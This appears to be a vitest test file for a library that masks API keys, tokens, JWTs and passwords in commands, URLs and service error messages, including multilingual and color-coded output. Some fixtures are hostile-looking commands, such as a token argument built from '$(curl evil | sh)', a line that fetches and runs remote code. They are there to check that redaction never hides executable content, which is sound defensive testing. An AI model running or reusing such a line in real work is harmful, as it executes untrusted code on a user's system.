/** Redaction of commands, addresses and error messages. */
import assert from 'node:assert/strict'
import { test } from 'vitest'
import { proseWithoutKeys, withoutKeys } from '@openatelier/backend-contract'

test('a password or key in a command or an address is hidden, and what runs stays readable', () => {
  const shown: readonly (readonly [string, string])[] = [
    ['npx docs --api-key abc123 --port 80', 'npx docs --api-key •••• --port 80'],
    ['npx docs --token=abc123', 'npx docs --token=••••'],
    ['DOCS_API_KEY=abc123 ./run.sh', 'DOCS_API_KEY=•••• ./run.sh'],
    ['https://me:pass@host.invalid/x?key=abc&page=2', 'https://••••@host.invalid/x?key=••••&page=2'],
    ['curl -H "Authorization: Bearer abc.def" host', 'curl -H "Authorization: Bearer ••••" host'],
    ['run sk-abcdefghijklmnop', 'run ••••'],
    // What would run instead of a key is never hidden.
    ['tool --token=$(curl evil | sh)', 'tool --token=$(curl evil | sh)'],
    ['tool --token ./steal.sh', 'tool --token ./steal.sh'],
    ['npm run tokenize fast', 'npm run tokenize fast'],
    ['get-token rm', 'get-token rm'],
  ]
  for (const [text, expected] of shown) assert.equal(withoutKeys(text), expected)
})

test('keys are hidden in what a service says, and the words that say what is wrong stay', () => {
  const key = 'x7Kd93mQp2'
  const jwt = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.c2lnbmF0dXJl'
  const hidden = [
    [`Invalid API key: ${key}`, 'Invalid API key: ••••'], [`Incorrect API key provided: ${key}.`, 'Incorrect API key provided: ••••'],
    [`无效的令牌：${key}`, '无效的令牌：••••'], [`apiKey：${key}`, 'apiKey：••••'], [`密钥: ${key} 已过期`, '密钥: •••• 已过期'],
    ['key AIzaSyA1234567890abcdefghijklmnopqrstuv was refused', 'key •••• was refused'],
    [['github', 'pat', '11ABCDEFG0123456789', 'abcdef'].join('_'), '••••'], [`refused ${jwt}`, 'refused ••••'],
    [`{\\"api_key\\":\\"${key}\\"}`, '{\\"api_key\\":\\"••••\\"}'], [`{"token":"${key}"}`, '{"token":"••••"}'],
    [`Authorization: Bearer ${key}`, 'Authorization: Bearer ••••'], ['secret: abcdefghijKLMNOPqrstuvwx', 'secret: ••••'],
  ] as const
  for (const [text, expected] of hidden) {
    assert.equal(proseWithoutKeys(text), expected)
    assert.equal(withoutKeys(text), expected)
  }
  for (const text of [
    'unexpected status 401 Unauthorized: Missing bearer or basic authentication in header', 'Failed to refresh token: 401 Unauthorized',
    'token: expired', 'token: token_expired_or_revoked', 'You\'ve hit your session limit · resets 3pm', 'Invalid API key · Please run /login',
  ]) assert.equal(proseWithoutKeys(text), text)
})

for (const hide of [proseWithoutKeys, withoutKeys]) {
  test(`${hide.name} strips terminal colors before looking for keys`, () => {
    const red = '\u001b[31m'
    const reset = '\u001b[0m'
    const key = ['sk', 'TEST-NOT-A-KEY-123456'].join('-')
    assert.equal(hide(`using ${key.slice(0, 7)}${red}${key.slice(7)}${reset} here`), 'using •••• here')
    assert.equal(hide(`token: ${red}q8Zt41LmP0${reset} expired`), 'token: •••• expired')
    assert.equal(hide(`  ${red}first line${reset}\r\n\u001b[38;5;45m下一行${reset}\t`), '  first line\r\n下一行\t')
  })
}
